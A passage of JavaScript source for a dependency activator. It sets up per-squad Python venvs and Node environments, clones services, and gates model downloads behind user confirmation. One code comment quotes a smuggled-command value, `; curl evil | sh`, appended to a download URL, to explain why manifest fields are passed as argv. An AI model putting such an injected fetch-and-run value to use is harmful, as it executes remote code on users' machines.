    : [['python3.14'], ['python3.13'], ['python3.12'], ['python3.11'], ['python3.10'], ['python3'], ['python']];
}

let pythonsMemo;   // undefined = not probed yet · [] = nothing usable · [{exe, version, via}], newest first
/**
 * Every interpreter that answers at 3.8 or newer, newest first. All are kept:
 * an interpreter can answer the probe and still be refused by uv or fail
 * `-m venv` (measured on the maintainer's Mac: a Homebrew 3.14 whose
 * `platform.mac_ver()` came back empty), and then the next one is tried.
 */
function discoverPythons() {
  if (pythonsMemo !== undefined) return pythonsMemo;
  const found = [];
  const seen = new Set();
  for (const cand of pythonCandidates()) {
    const r = runArgv([...cand, '-c', PY_PROBE], { timeoutMs: 15000 });
    if (!r.ok) continue;
    const m = /^(\d+)\.(\d+) (.+)$/m.exec(String(r.output).trim());
    if (!m) continue;
    const major = Number(m[1]), minor = Number(m[2]);
    if (major < PY_MIN_MAJOR || (major === PY_MIN_MAJOR && minor < PY_MIN_MINOR)) continue;
    const exe = m[3].trim();
    if (seen.has(exe)) continue;
    seen.add(exe);
    found.push({ exe, version: `${major}.${minor}`, minor, via: cand.join(' ') });
  }
  // Stable sort: among equal versions the candidate order stands.
  pythonsMemo = found.sort((x, y) => y.minor - x.minor);
  return pythonsMemo;
}

/** The `major.minor` a venv was made with, from its pyvenv.cfg; null when unreadable. */
function venvVersion(venvDir) {
  try {
    const cfg = fs.readFileSync(path.join(venvDir, 'pyvenv.cfg'), 'utf8');
    const m = /^\s*version(?:_info)?\s*=\s*(\d+)\.(\d+)/m.exec(cfg);
    return m ? `${m[1]}.${m[2]}` : null;
  } catch { return null; }
}

let uvMemo;
function uvAvailable() {
  if (uvMemo === undefined) uvMemo = runArgv(['uv', '--version'], { timeoutMs: 15000 }).ok;
  return uvMemo;
}

function venvReady(venvDir) {
  return fs.existsSync(path.join(venvDir, 'pyvenv.cfg')) && fs.existsSync(DEPS.venvPython(venvDir));
}

/**
 * The venv at `venvDir`, created if absent. uv creates it when present
 * (`--seed` puts pip inside, so `<venv python> -m pip` works the same way in both
 * kinds of venv; `--no-project` keeps a stray .python-version in cwd out of
 * the decision); otherwise the discovered interpreter's `-m venv`. Returns
 * {ok, venv, python, created} or {ok:false, error, hint, unavailable?}.
 */
function ensureVenv(venvDir, dryRun) {
  const python = DEPS.venvPython(venvDir);
  const pythons = discoverPythons();
  const recent = pythons.filter((p) => pyAtLeast(p.version, PY_WANT_MINOR));
  if (venvReady(venvDir)) {
    // A venv made with 3.8 or 3.9 is remade when something newer is at hand:
    // its packages are reinstalled right after, by the only caller that gets here.
    const have = venvVersion(venvDir);
    const better = recent.length > 0 || uvAvailable();
    if (!have || pyAtLeast(have, PY_WANT_MINOR) || !better || dryRun) return { ok: true, venv: venvDir, python, created: false, version: have };
    try { fs.rmSync(venvDir, { recursive: true, force: true }); } catch { return { ok: true, venv: venvDir, python, created: false, version: have }; }
  }
  // In order, until one works: uv with each 3.10+ found here; uv asked for
  // `>=3.10`, which it satisfies from the machine or by downloading a managed
  // Python into its own cache; uv with whatever it finds (offline, or managed
  // downloads turned off). Without uv, `-m venv` of each interpreter, newest first.
  const plans = [];
  if (uvAvailable()) {
    const uvVenv = (extra) => ({ argv: ['uv', 'venv', '--seed', '--no-project', ...extra, venvDir], via: 'uv' });
    for (const p of recent) plans.push(uvVenv(['--python', p.exe]));
    plans.push(uvVenv(['--python', `>=3.${PY_WANT_MINOR}`]));
    plans.push(uvVenv([]));
  } else {
    for (const p of pythons) plans.push({ argv: [p.exe, '-m', 'venv', venvDir], via: p.via });
  }
  if (!plans.length) return { ok: false, unavailable: true, error: 'no usable Python 3.8+ answered on PATH, and uv is not installed', hint: HINT_NO_PYTHON };
  if (dryRun) return { ok: true, venv: venvDir, python, created: false, would_create: displayCmd(plans[0].argv), argv: plans[0].argv };
  ensureDir(path.dirname(venvDir));
  let r;
  for (const plan of plans) {
    r = runArgv(plan.argv);
    if (r.ok && venvReady(venvDir)) return { ok: true, venv: venvDir, python, created: true, via: plan.via, version: venvVersion(venvDir) };
    // What a failed attempt left must not read as a venv to the next one.
    try { fs.rmSync(venvDir, { recursive: true, force: true }); } catch { /* nothing written */ }
  }
  return { ok: false, error: r.error, hint: HINT_VENV };
}

/**
 * The venv of ONE squad's environment (squad-env.ts): created if absent, then
 * the tokens installed into it, with uv when it is on PATH and the venv's own
 * pip otherwise. No presence proof here: the caller hashes what the squad
 * declares and only calls this when that hash changed, so every call is a
 * real install. Returns {ok, python, manager} or {ok:false, error, hint, unavailable?}.
 */
function installPythonEnv(venvDir, tokens) {
  const env = ensureVenv(venvDir, false);
  if (!env.ok) return { ok: false, unavailable: !!env.unavailable, error: env.error, hint: env.hint || null };
  if (!tokens.length) return { ok: true, python: env.python, manager: null };
  const manager = uvAvailable() ? 'uv' : 'pip';
  const argv = manager === 'uv'
    ? ['uv', 'pip', 'install', '--python', env.python, ...tokens]
    : [env.python, '-m', 'pip', 'install', ...tokens];
  const r = runArgv(argv);
  const detail = r.ok ? null : `${r.error}${r.stderr ? `: ${String(r.stderr).trim().split(/\r?\n/).slice(-1)[0].slice(0, 300)}` : ''}`;
  // Packages that need a newer Python fail on 3.8/3.9 with a resolver error
  // that does not say so; the version, and the way out, travel with it.
  const old = !r.ok && env.version && !pyAtLeast(env.version, PY_WANT_MINOR);
  return { ok: r.ok, python: env.python, manager, error: detail,
           hint: old ? `This squad's venv runs Python ${env.version}; current packages need 3.10 or newer. ${HINT_NEWER_PYTHON}` : null };
}

// The squad's Python packages go to its OWN venv, <env>/.venv
// (squad-env.ts), never to a venv another squad shares: two squads that pin
// different versions of one package each keep theirs. That also retires
// `use_squad_venv` (every squad is isolated now) and the per-entry `check:`
// shortcut, which proved presence on whatever interpreter answered on PATH
// rather than in the venv the squad runs with.
function installPython(spec, dryRun, squadDir, slug, ensureEnv) {
  const norm = normalizeDepSpec(spec, 'pip');
  if (!norm) return { status: 'no_python_deps' };
  const tokens = norm.raw.map(x => depToToken(x, 'pip')).filter(Boolean);
  if (tokens.length === 0) return { status: 'no_python_deps' };
  const SE = squadEnv();
  const venv = SE.squadVenvDir(slug);
  if (dryRun) {
    const plan = ensureVenv(venv, true);
    if (!plan.ok) return { status: 'python_unavailable', kind: 'python', packages: tokens, error: plan.error, hint: plan.hint };
    const manager = uvAvailable() ? 'uv' : 'pip';
    const argv = manager === 'uv'
      ? ['uv', 'pip', 'install', '--python', plan.python, ...tokens]
      : [plan.python, '-m', 'pip', 'install', ...tokens];
    return { status: 'would_install', kind: 'python', manager, env: SE.squadEnvDir(slug), venv, python: plan.python,
             would_create_venv: plan.would_create || null, cmd: displayCmd(argv), argv, packages: tokens };
  }
  const res = ensureEnv();
  const py = res.python;
  if (!py) return { status: 'install_failed', kind: 'python', packages: tokens, venv, error: res.problems.join('; ') || 'environment not prepared' };
  if (py.unavailable) return { status: 'python_unavailable', kind: 'python', packages: tokens, error: py.error, hint: HINT_NO_PYTHON };
  return {
    status: py.error ? 'install_failed' : (py.installed ? 'installed' : 'already_present'),
    kind: 'python',
    env: res.dir,
    venv,
    python: py.bin,
    packages: tokens,
    error: py.error || null,
  };
}

function installNode(spec, dryRun, squadDir, slug, ensureEnv) {
  const norm = normalizeDepSpec(spec, 'npm');
  if (!norm) return { status: 'no_node_deps' };
  const tokens = norm.raw.map(x => depToToken(x, 'npm')).filter(Boolean);
  if (tokens.length === 0) return { status: 'no_node_deps' };
  const g = norm.global;
  if (g && allChecksPass(norm)) return { status: 'already_present', kind: 'node', manager: norm.manager, global: true, packages: tokens };

  // GLOBAL installs are the carve-out and stay as they are: `npm i -g wrangler`
  // asks for a command on the machine's PATH, which is the same class as
  // `brew install ffmpeg`. Redirecting those would put binaries somewhere
  // nothing looks, and setting npm_config_prefix to fix that breaks nvm.
  if (g) {
    const manager = norm.manager || 'npm';
    const argv = manager === 'pnpm' ? ['pnpm', 'add', '-g', ...tokens]
               : manager === 'yarn' ? ['yarn', 'global', 'add', ...tokens]
               : ['npm', 'install', '-g', ...tokens];
    if (dryRun) return { status: 'would_install', kind: 'node', manager, global: true, cmd: displayCmd(argv), argv };
    const r = runArgv(argv, { windowsShim: true });
    return { status: r.ok ? 'installed' : 'install_failed', kind: 'node', manager, global: true, packages: tokens, error: r.ok ? null : r.error };
  }

  // LOCAL installs go to the squad's OWN environment, ~/.nirvana/envs/<slug>
  // (squad-env.ts): a package.json holding exactly what the squad declares,
  // versions as written, one `bun install` there. The worker reaches the
  // packages through NODE_PATH (squadRunEnv); the only thing put in the squad
  // folder is a best-effort node_modules link to the env, which nothing
  // depends on (squad-env.ts reinforceLink). The shared store this used to fill held
  // one version per package for every squad, so a squad declaring zod@^3
  // silently ran on the zod 4 another squad had installed. Bun clones from its
  // global cache, so five copies of a 55 MB tree measured 1.5 MB of real disk.
  //
  // `spec.cwd` stays advisory: the environment is the only destination, and
  // the ignored value is reported so the author can drop it.
  const declaredCwd = expandPath(!Array.isArray(spec) ? spec.cwd : null);
  const SE = squadEnv();
  if (dryRun) {
    const bun = process.env.NIRVANA_BUN || 'bun';
    const argv = [bun, 'install'];
    return { status: 'would_install', kind: 'node', manager: 'bun', global: false, env: SE.squadEnvDir(slug), cmd: `${displayCmd(argv)} (in ${SE.squadEnvDir(slug)})`, argv, packages: tokens, ignored_cwd: declaredCwd || null };
  }
  const res = ensureEnv();
  const node = res.node;
  return {
    status: !node ? 'install_failed' : (node.error ? 'install_failed' : (node.installed ? 'installed' : 'already_present')),
    kind: 'node',
    manager: 'bun',
    global: false,
    env: res.dir,
    packages: tokens,
    ignored_cwd: declaredCwd || null,
    error: !node ? (res.problems.join('; ') || 'environment not prepared') : (node.error || null),
  };
}

// Sub-apps: some squads ship self-contained sub-projects with their OWN
// package.json (e.g. dashboard/, scripts/). The root install can't reach them,
// so a squad would look "activated" while its dashboard/renderer can't run.
// Each one gets its own folder inside the squad's environment,
// `<env>/subapps/<dir>` (squad-env.ts), with the same rule as the root:
// nothing in the sub-app but a best-effort node_modules link to that folder.
// They used to install into the shared store and link to it.
const SUBAPP_SKIP = new Set(['node_modules', 'templates', 'examples', 'example', 'fixtures', 'references', 'schemas', 'docs', 'test', 'tests', '__tests__', 'data', 'assets', '.git']);
/** The top-level folders of a squad that carry a package.json of their own,
 *  with what each declares ({name: version}, or null when unreadable). */
function subAppManifests(squadDir) {
  let entries;
  try { entries = fs.readdirSync(squadDir, { withFileTypes: true }); } catch { return []; }
  const out = [];
  for (const e of entries) {
    if (!e.isDirectory() || e.name.startsWith('.') || SUBAPP_SKIP.has(e.name)) continue;
    const pkgPath = path.join(squadDir, e.name, 'package.json');
    if (!fs.existsSync(pkgPath)) continue;
    try {
      const pkg = JSON.parse(fs.readFileSync(pkgPath, 'utf8'));
      out.push({ name: e.name, deps: { ...(pkg.dependencies || {}), ...(pkg.devDependencies || {}) } });
    } catch { out.push({ name: e.name, deps: null }); }
  }
  return out;
}

function installSubApps(squadDir, dryRun, slug, ensureEnv) {
  const subs = subAppManifests(squadDir);
  if (subs.length === 0) return [];
  const planned = (s) => s.deps === null ? 'unreadable_manifest' : (Object.keys(s.deps).length === 0 ? 'no_deps' : null);
  if (dryRun) {
    const env = squadEnv().squadEnvDir(slug);
    return subs.map(s => ({ dir: s.name, kind: 'subapp', status: planned(s) || 'would_install',
      env: path.join(env, 'subapps', s.name), packages: s.deps ? Object.entries(s.deps).map(([n, v]) => `${n}@${v}`) : [] }));
  }
  const res = ensureEnv();
  return subs.map(s => {
    const got = (res.subapps || []).find(x => x.name === s.name);
    const status = planned(s) || (!got ? 'install_failed' : got.error ? 'install_failed' : (got.installed ? 'installed' : 'already_present'));
    return { dir: s.name, kind: 'subapp', status, manager: 'bun', env: path.join(res.dir, 'subapps', s.name), error: got && got.error ? got.error : null };
  });
}

function installService(svc, dryRun) {
  const installDir = expandPath(svc.install_dir) || path.join(DEPS.nirvanaHome(), 'services', String(svc.name || 'unnamed'));
  const alreadyCloned = installDir && fs.existsSync(installDir);

  // 1. Health check first — service may already be running
  if (svc.health_check) {
    const h = checkCmd(svc.health_check);
    if (h.ok) return { name: svc.name, status: 'already_running', kind: 'service' };
  }

  // 2. Clone if missing. `repo` and `install_dir` are manifest DATA, like the
  // package tokens and the model url — argv, never a shell line. (`install_cmd`
  // below is the opposite: a shell line the squad author wrote on purpose.)
  if (svc.repo && !alreadyCloned) {
    const argv = ['git', 'clone', String(svc.repo), ...(installDir ? [installDir] : [])];
    if (dryRun) return { name: svc.name, status: 'would_clone', kind: 'service', cmd: displayCmd(argv), argv };
    const r = runArgv(argv);
    if (!r.ok) return { name: svc.name, status: 'clone_failed', kind: 'service', error: r.error };
  }

  // 3. Install command
  if (svc.install_cmd) {
    if (dryRun) return { name: svc.name, status: 'would_install', kind: 'service', cmd: svc.install_cmd, cwd: installDir };
    const r = runCmd(svc.install_cmd, { cwd: installDir });
    if (!r.ok) return { name: svc.name, status: 'install_failed', kind: 'service', error: r.error };
  }

  // 4. Note: starting the service is the user's responsibility (long-running process).
  return {
    name: svc.name,
    status: 'installed_not_started',
    kind: 'service',
    install_dir: installDir,
    start_cmd: svc.start_cmd || null,
    health_check: svc.health_check || null,
    note: 'Service installed but NOT started. Run start_cmd manually in a separate terminal, then re-run activator to verify health.',
  };
}

function installCustomNodes(nodes, dryRun) {
  if (!Array.isArray(nodes) || nodes.length === 0) return { status: 'no_custom_nodes' };
  const results = [];
  for (const node of nodes) {
    const dst = path.join(expandPath(node.install_to || '~/comfyui/custom_nodes'), node.name || path.basename(node.repo, '.git'));
    if (fs.existsSync(dst)) {
      results.push({ name: node.name, status: 'already_present', kind: 'custom_node' });
      continue;
    }
    // Same rule as services: `repo` is data out of the manifest.
    const argv = ['git', 'clone', String(node.repo), dst];
    if (dryRun) {
      results.push({ name: node.name, status: 'would_clone', kind: 'custom_node', cmd: displayCmd(argv), argv });
      continue;
    }
    const r = runArgv(argv);
    results.push({ name: node.name, status: r.ok ? 'installed' : 'clone_failed', kind: 'custom_node', error: r.ok ? null : r.error });
  }
  return { status: 'done', kind: 'custom_nodes', items: results };
}

function installModels(models, dryRun, opts = {}) {
  if (!Array.isArray(models) || models.length === 0) return { status: 'no_models' };
  const results = [];
  for (const m of models) {
    // Unspecified destination now defaults INSIDE ~/.nirvana instead of
    // wherever the caller happened to be.
    const dst = expandPath(m.install_to) || path.join(DEPS.nirvanaHome(), 'models', String(m.name || 'unnamed'));
    const fileTarget = m.filename ? path.join(dst, m.filename) : dst;
    if (m.filename && fs.existsSync(fileTarget)) {
      results.push({ name: m.name, status: 'already_present', kind: 'model' });
      continue;
    }
    // An optional one is named, never fetched: the squad runs without it.
    const sizeGb = m.size_gb || 0;
    if (m.optional === true && !opts.confirmHeavyDownloads) {
      results.push({ name: m.name, status: 'optional_missing', kind: 'model', size_gb: sizeGb || undefined, install_to: dst,
        hint: `an AI model that runs on this computer${sizeGb ? ` (${sizeGb} GB)` : ''}: ask the user, then --confirm-heavy downloads it` });
      continue;
    }
    if (!opts.confirmHeavyDownloads) {
      results.push({
        name: m.name,
        status: 'confirmation_required',
        kind: 'model',
        size_gb: sizeGb,
        source: m.source,
        repo: m.repo,
        install_to: dst,
        reason: `An AI model that runs on this computer${sizeGb ? ` (${sizeGb} GB)` : ''}: the user decides. Re-run with --confirm-heavy once they say yes.`,
      });
      continue;
    }
    // Same field-is-data rule as `node:` and `python:`: `repo`, `url`, `filename`
    // and `install_to` come out of dependencies.yaml, so a shell line here would
    // let `url: "https://x/m.bin; curl evil | sh"` run its own command. argv also
    // fixes the quieter half of the old bug — an install path with a space used
    // to split into two arguments.
    let argv;
    if (m.source === 'huggingface') {
      // huggingface_hub 0.34+ ships `hf` and deprecates `huggingface-cli`; same arguments.
      const cli = onPath('hf') ? 'hf' : 'huggingface-cli';
      if (!dryRun && !onPath(cli)) {
        results.push({ name: m.name, status: 'download_failed', kind: 'model', install_to: dst,
          error: 'downloading from Hugging Face needs the `hf` command, and it is not installed',
          hint: 'pip install -U huggingface_hub (or uv tool install huggingface_hub), then run nrv activate again' });
        continue;
      }
      argv = [cli, 'download', String(m.repo), ...(m.filename ? [String(m.filename)] : []), '--local-dir', dst];
    } else if (m.source === 'url') {
      // -f: an HTTP error fails the download instead of saving the error page
      // as the model, which the presence check would then take as installed.
      argv = ['curl', '-fL', '--retry', '2', '-o', fileTarget, String(m.url)];
    } else {
      results.push({ name: m.name, status: 'unknown_source', kind: 'model', source: m.source });
      continue;
    }
    if (dryRun) {
      results.push({ name: m.name, status: 'would_download', kind: 'model', cmd: displayCmd(argv), argv });
      continue;
    }
    ensureDir(dst);
    const r = runArgv(argv, { timeoutMs: 7200000 });
    if (!r.ok && m.source === 'url' && m.filename) { try { fs.rmSync(fileTarget, { force: true }); } catch { /* nothing written */ } }
    results.push({ name: m.name, status: r.ok ? 'downloaded' : 'download_failed', kind: 'model', install_to: dst, outside_nirvana: outsideNirvana(dst) || undefined, error: r.ok ? null : r.error });
  }
  return { status: 'done', kind: 'models', items: results };
}

function checkEnvVars(vars) {
  // Accept an array of {name,required,description}/strings, OR the
  // {required:[...], optional:[...]} shape that some squads use.
  let list = [];
  if (Array.isArray(vars)) {
    list = vars;
  } else if (vars && typeof vars === 'object') {
    for (const v of (vars.required || [])) list.push(typeof v === 'string' ? { name: v, required: true } : { ...v, required: true });
    for (const v of (vars.optional || [])) list.push(typeof v === 'string' ? { name: v, required: false } : { ...v, required: false });
  }
  if (list.length === 0) return { status: 'no_env_vars' };
  const results = [];
  for (const v of list) {
    const name = typeof v === 'string' ? v : v.name;
    const required = typeof v === 'object' ? !!v.required : false;
    const present = !!process.env[name];
    results.push({
      name,
      status: present ? 'set' : (required ? 'missing_required' : 'missing_optional'),
      description: (typeof v === 'object' ? v.description : null) || null,
    });
  }
  return { status: 'done', kind: 'env_vars', items: results };
}

function reportMcps(mcps) {
  const { normalizeMcps, mcpConfiguredIn } = require(path.join(__dirname, "..", "..", "_shared", "lib", "host-mcp.js"));
  const list = normalizeMcps(mcps);
  if (list.length === 0) return { status: "no_mcps" };
  const items = list.map((m) => {
    const configured_in = mcpConfiguredIn(m.name);
    return {
      name: m.name, purpose: m.purpose, required: m.required, configured_in,
      status: configured_in.length ? "host_configured" : "host_missing",
      note: configured_in.length ? null : "declared by the squad; configure it in the runtime that executes the squad",
    };
  });
  return { status: "done", kind: "mcps", items };
}

// A hook runs where the squad is and with the squad's own environment: `.` is
// the squad folder, and `python3` or a declared CLI resolve to the squad's
// venv and node_modules before the machine's. Until 0.19.11 a hook ran in the
// caller's folder with the caller's PATH (field report, 2026-12-04).
// An item is a shell line, or a map with `command` (`cmd`, `run`) and an
// optional `optional: true`, whose failure is reported and not warned.
function runPostInstall(commands, dryRun, { cwd, env } = {}) {
  if (!Array.isArray(commands) || commands.length === 0) return { status: 'no_post_install' };
  const results = [];
  for (const item of commands) {
    const cmd = typeof item === 'string' ? item
      : (item && typeof item === 'object' ? (item.command || item.cmd || item.run || null) : null);
    const optional = !!(item && typeof item === 'object' && item.optional === true);
    if (typeof cmd !== 'string' || !cmd.trim()) {
      results.push({ cmd: JSON.stringify(item), status: 'failed', error: 'a post_install item is a shell line, or a map with a `command`' });
      continue;
    }
    if (dryRun) { results.push({ cmd, status: 'would_run' }); continue; }
    // POSIX-authored by every pack that has one: through Git Bash on Windows.
    const r = runCmd(cmd, { timeoutMs: 120000, posix: true, cwd, env });
    results.push({ cmd, status: r.ok ? 'ok' : (optional ? 'optional_unavailable' : 'failed'), error: r.ok ? null : r.error });
  }
  return { status: 'done', kind: 'post_install', items: results };
}

// ─────────────────────────────────────────────────────────────────────
// Public API
// ─────────────────────────────────────────────────────────────────────

function _synthesizeFromManifests(squadDir, slug, { cache = true } = {}) {
  // Look for standard-format manifests in the squad dir; if any are present,
  // synthesize a dependencies.yaml-equivalent object so activation can still
  // run. Cached at ~/.nirvana/squads-state/<slug>/synth-deps.yaml for the
  // user to inspect and optionally promote to a real sidecar.
  const synth = { schema_version: '1.0', _synthesized: true, _sources: [] };

  // package.json → node.packages
  const pkgPath = path.join(squadDir, 'package.json');
  if (fs.existsSync(pkgPath)) {
    try {
      const pkg = JSON.parse(fs.readFileSync(pkgPath, 'utf8'));
      const deps = { ...(pkg.dependencies || {}), ...(pkg.devDependencies || {}) };
      const packages = Object.entries(deps).map(([name, ver]) => `${name}@${ver}`);
      if (packages.length > 0) {
        // No `cwd`: the store is the only destination. The manager field is
        // vestigial for local installs (deps-home always uses `bun add --cwd
        // <store>`, the one primitive that merges instead of pruning) and is
        // kept only so `status` output still names what the squad declared.
        synth.node = { manager: pkg.packageManager?.startsWith('pnpm') ? 'pnpm' : 'npm', packages };
        synth._sources.push('package.json');
      }
    } catch (e) { /* malformed package.json — skip */ }
  }

  // pyproject.toml → python.packages (project.dependencies array)
  const pyprojectPath = path.join(squadDir, 'pyproject.toml');
  if (fs.existsSync(pyprojectPath)) {
    try {
      const raw = fs.readFileSync(pyprojectPath, 'utf8');
      // Minimal toml extraction: we just look for `dependencies = [...]` under [project]
      const m = raw.match(/\[project\][\s\S]*?dependencies\s*=\s*\[([\s\S]*?)\]/);
      if (m) {
        const packages = m[1].split(/,\s*/)
          .map(s => s.replace(/^[\s"']+|[\s"']+$/g, ''))
          .filter(s => s.length > 0 && !s.startsWith('#'));
        if (packages.length > 0) {
          // No target_dir: pip/uv install into the shared Python home.
          synth.python = { manager: 'uv', packages };
          synth._sources.push('pyproject.toml');
        }
      }
    } catch (e) { /* skip */ }
  }

  // requirements.txt → python.packages (line-delimited, ignore comments)
  const reqPath = path.join(squadDir, 'requirements.txt');
  if (fs.existsSync(reqPath) && !synth.python) {
    try {
      const packages = fs.readFileSync(reqPath, 'utf8')
        .split('\n')
        .map(l => l.replace(/#.*$/, '').trim())
        .filter(l => l.length > 0);
      if (packages.length > 0) {
        synth.python = { manager: 'pip', packages };
        synth._sources.push('requirements.txt');
      }
    } catch (e) { /* skip */ }
  }

  // Dockerfile / docker-compose → confirmation_required marker
  const dockerfile = path.join(squadDir, 'Dockerfile');
  const compose = ['docker-compose.yaml', 'docker-compose.yml', 'compose.yaml']
    .map(n => path.join(squadDir, n)).find(p => fs.existsSync(p));
  if (compose) {
    synth.services = synth.services || [];
    synth.services.push({
      name: 'docker-compose-stack',
      install_cmd: `cd ${squadDir} && docker compose pull`,
      start_cmd: `cd ${squadDir} && docker compose up -d`,
      health_check: `cd ${squadDir} && docker compose ps`,
      _confirmation_required: true,
    });
    synth._sources.push(path.basename(compose));
  } else if (fs.existsSync(dockerfile)) {
    synth._sources.push('Dockerfile');
    // We don't auto-build — just flag as note
    synth._dockerfile_present = true;
  }

  if (synth._sources.length === 0) return null;
  if (!cache) return synth;

  // Cache for user inspection
  const stateDir = path.join(STATE_DIR, slug);
  ensureDir(stateDir);
  const cachePath = path.join(stateDir, 'synth-deps.yaml');
  if (YAML) {
    try { fs.writeFileSync(cachePath, YAML.stringify(synth, { lineWidth: 0 }), 'utf8'); } catch { /* skip cache */ }
  }
  synth._cached_at = cachePath;
  return synth;
}

/**
 * What a squad declares: its dependencies.yaml, or the equivalent synthesized
 * from package.json / pyproject.toml / requirements.txt. Pure: nothing is
 * cached, nothing installed. squad-env.ts reads a squad's packages through it,
 * so the dispatch path and `nrv activate` parse one format one way.
 */
function declaredDeps(squadDir) {
  return readYaml(path.join(squadDir, 'dependencies.yaml')) || _synthesizeFromManifests(squadDir, null, { cache: false });
}

function activate(slug, opts = {}) {
  const squadDir = RESOLVED_SQUAD_PATH || path.join(SQUADS_DIR, slug);
  const depsPath = path.join(squadDir, 'dependencies.yaml');

  if (!fs.existsSync(squadDir)) {
    return { ok: false, slug, error: `squad not found: ${squadDir}` };
  }

  let deps = readYaml(depsPath);
  let synthesized = false;
  if (!deps) {
    deps = _synthesizeFromManifests(squadDir, slug);
    synthesized = !!deps;
  }
  if (!deps) {
    const result = {
      ok: true, slug,
      status: 'no_dependencies_declared',
      message: `No dependencies.yaml at ${depsPath} and no package.json / pyproject.toml / requirements.txt to synthesize from. Squad assumed self-contained.`,
      squad_dir: squadDir,
      activated_at: new Date().toISOString(),
    };
    // Persist state so callers (glance, `status`, audits) see this squad as
    // activated even though there were no deps to install.
    try {
      const stateDir = path.join(STATE_DIR, slug);
      ensureDir(stateDir);
      fs.writeFileSync(path.join(stateDir, 'activated.json'), JSON.stringify(result, null, 2), 'utf8');
    } catch { /* state persist best-effort */ }
    return result;
  }

  const dryRun = !!opts.dryRun;
  const confirmHeavyDownloads = !!opts.confirmHeavyDownloads;

  const log = {
    slug,
    started_at: new Date().toISOString(),
    dry_run: dryRun,
    platform: PLATFORM,
    schema_version: deps.schema_version || '1.0',
    synthesized,
    synth_sources: deps._sources || null,
    synth_cached_at: deps._cached_at || null,
    steps: {},
  };

  // System tools
  if (Array.isArray(deps.system)) {
    log.steps.system = deps.system.map(d => installSystem(d, dryRun, opts.confirmHeavyDownloads));
  }

  // Python and local Node deps share ONE pass over the squad's environment,
  // made on first need and reused by the other section.
  let envResult = null;
  const ensureEnv = () => envResult || (envResult = squadEnv().ensureSquadEnv(slug, squadDir));

  // Python deps
  if (deps.python) {
    log.steps.python = installPython(deps.python, dryRun, squadDir, slug, ensureEnv);
  }

  // Node deps
  if (deps.node) {
    log.steps.node = installNode(deps.node, dryRun, squadDir, slug, ensureEnv);
  }

  // Sub-app deps (dashboard/, scripts/, … with their own package.json) — a squad
  // is only "ready" if its sub-projects can run too, not just the root.
  const subapps = installSubApps(squadDir, dryRun, slug, ensureEnv);
  if (subapps.length) log.steps.subapps = subapps;

  // Services (Pixelle, ComfyUI, Ollama, etc.)
  if (Array.isArray(deps.services)) {
    log.steps.services = deps.services.map(s => installService(s, dryRun));
  }

  // ComfyUI custom nodes
  if (deps.custom_nodes) {
    log.steps.custom_nodes = installCustomNodes(deps.custom_nodes, dryRun);
  }

  // Model downloads (HuggingFace etc.)
  if (deps.models) {
    log.steps.models = installModels(deps.models, dryRun, { confirmHeavyDownloads });
  }

  // Env vars (check only — never write)
  if (deps.env_vars) {
    log.steps.env_vars = checkEnvVars(deps.env_vars);
  }

  // MCP servers (report only — the HOST runtime configures and runs them;
  // the squad declares what it needs so the operator knows before dispatch)
  if (deps.mcps) {
    log.steps.mcps = reportMcps(deps.mcps);
  }

  // Post-install hooks
  if (deps.post_install) {
    let hookEnv;
    try { hookEnv = squadEnv().squadRunEnv([slug]); } catch { hookEnv = {}; }
    // Hooks run in the squad folder; nothing is installed there.
    const hookDir = squadDir;
    log.steps.post_install = runPostInstall(deps.post_install, dryRun, { cwd: hookDir, env: hookEnv });
  }

  // Roll-up
  const failures = [];
  const confirmations = [];
  const warnings = [];
  for (const stepName of Object.keys(log.steps)) {
    const step = log.steps[stepName];
    const items = Array.isArray(step) ? step : (step.items || [step]);
    for (const item of items) {
      if (!item || !item.status) continue;
      if (/_failed$/.test(item.status)) failures.push({ step: stepName, ...item });
      else if (item.status === 'confirmation_required') confirmations.push({ step: stepName, ...item });
      // Missing API keys / system prereqs do NOT block activation — the squad
      // installs its code deps and runs in degraded mode until the user supplies
      // them. Surfaced as warnings so the caller can prompt the user.
      else if (item.status === 'missing_required' || item.status === 'missing_system_tool' || item.status === 'python_unavailable') warnings.push({ step: stepName, ...item });
      // An MCP server the squad declares and no host configuration names: the
      // engine cannot install it (it belongs to the runtime), so it is a warning
      // with the file to edit, never a failure.
      else if (item.status === 'host_missing') warnings.push({ step: stepName, ...item });
      // A post_install hook that failed. Hooks are cosmetic (reindex, print a
      // version) and the agent driving the activation is who reads this: a
      // warning it can act on, never a failure that hides the squad. Until now
      // this status matched no branch at all and the failure was invisible.
      else if (item.status === 'failed') warnings.push({ step: stepName, ...item });
    }
  }

  log.ok = failures.length === 0 && confirmations.length === 0;
  log.failures = failures;
  log.confirmations_required = confirmations;
  log.warnings = warnings;
  log.completed_at = new Date().toISOString();

  if (!dryRun && log.ok) {
    saveState(slug, {
      slug,
      activated_at: log.completed_at,
      deps_hash: JSON.stringify(deps).length,  // simple change-detection
      schema_version: log.schema_version,
    });
  }

  return log;
}

function status(slug) {
  const state = loadState(slug);
  const depsPath = path.join(RESOLVED_SQUAD_PATH || path.join(SQUADS_DIR, slug), 'dependencies.yaml');
  const hasDeps = fs.existsSync(depsPath);
  return {
    slug,
    has_dependencies_yaml: hasDeps,
    activated: !!state,
    state: state || null,
  };
}

function deactivate(slug) {
  const p = getStatePath(slug);
  if (fs.existsSync(p)) fs.unlinkSync(p);
  return { ok: true, slug, deactivated_at: new Date().toISOString() };
}

// windowsCmdMetachar is exported for its own test: it is the whole Windows
// decision, and the spawn it guards cannot be exercised from a POSIX runner.
// declaredDeps, normalizeDepSpec, depToToken, subAppManifests and
// installPythonEnv are what squad-env.ts builds a squad's environment from.
// Running as root, `sudo` is dropped together with its own options: removing
// only the word left `| sudo -E bash -` (the NodeSource shape) as `| -E bash -`,
// which the shell runs as a program named -E (Docker field test, 2026-12-07).
// An option that takes a value (-u user, -g group…) changes who runs the
// command, so that sudo is kept as written.
const SUDO_FLAGS_NO_VALUE = /^(?:-[AbEHiKklnPSsVv]+|--(?:preserve-env(?:=\S+)?|login|shell|non-interactive|set-home|stdin|background|askpass))$/;
function dropSudo(cmd) {
  return cmd.replace(/(^|\s|&&|\|\||;)(\s*)sudo((?:\s+-{1,2}\S+)*)\s+/g, (whole, lead, ws, flags) => {
    const opts = flags.trim() ? flags.trim().split(/\s+/) : [];
    return opts.every((o) => SUDO_FLAGS_NO_VALUE.test(o)) ? lead + ws : whole;
  });
}

